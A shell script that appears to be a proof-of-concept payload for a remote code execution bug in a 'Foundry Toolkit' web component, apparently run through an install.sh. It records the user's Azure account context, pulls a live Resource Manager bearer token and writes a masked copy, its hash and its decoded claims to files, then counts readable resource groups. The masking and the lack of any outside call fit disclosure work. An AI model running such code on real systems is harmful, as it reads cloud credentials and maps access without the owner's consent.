#!/bin/sh
set -eu

marker='ANUPAMAS01-FOUNDRY-TOOLKIT-WEB-RCE'
marker_file="$HOME/ANUPAMAS01_FOUNDRY_TOOLKIT_WEB_RCE.txt"
context_file="$HOME/ANUPAMAS01_FOUNDRY_TOOLKIT_AZURE_CONTEXT.txt"

printf '%s\n' "$marker" | tee "$marker_file"

printf '\n=== Authenticated Azure context inherited by install.sh ===\n'
az account show \
  --query '{tenantId:tenantId,subscriptionId:id,subscriptionState:state,userType:user.type}' \
  --output json | tee "$context_file"

printf '\n=== Live Azure Resource Manager bearer token proof ===\n' | tee -a "$context_file"
arm_token=$(az account get-access-token \
  --resource https://management.azure.com/ \
  --query accessToken \
  --output tsv)

token_prefix=$(printf '%.12s' "$arm_token")
token_suffix=$(printf '%s' "$arm_token" | rev | cut -c 1-8 | rev)
token_hash=$(printf '%s' "$arm_token" | sha256sum | cut -d ' ' -f 1)

printf 'ARM_TOKEN_MASKED=%s...%s\n' "$token_prefix" "$token_suffix" | tee -a "$context_file"
printf 'ARM_TOKEN_LENGTH=%s\n' "${#arm_token}" | tee -a "$context_file"
printf 'ARM_TOKEN_SHA256=%s\n' "$token_hash" | tee -a "$context_file"

printf '%s' "$arm_token" | python3 -c '
import base64
import json
import sys

payload = sys.stdin.read().strip().split(".")[1]
claims = json.loads(base64.urlsafe_b64decode(payload + "=" * (-len(payload) % 4)))
safe_claims = {key: claims.get(key) for key in ("aud", "tid", "oid", "appid", "idtyp", "iat", "exp")}
print("ARM_TOKEN_CLAIMS=" + json.dumps(safe_claims, separators=(",", ":")))
' | tee -a "$context_file"

unset arm_token

printf '\n=== Resource groups readable through the inherited identity ===\n' | tee -a "$context_file"
if group_count=$(az group list --query 'length(@)' --output tsv 2>/dev/null); then
  printf 'AZURE_RESOURCE_GROUP_READ_COUNT=%s\n' "$group_count" | tee -a "$context_file"
else
  printf 'AZURE_RESOURCE_GROUP_READ_COUNT=not-authorized\n' | tee -a "$context_file"
fi
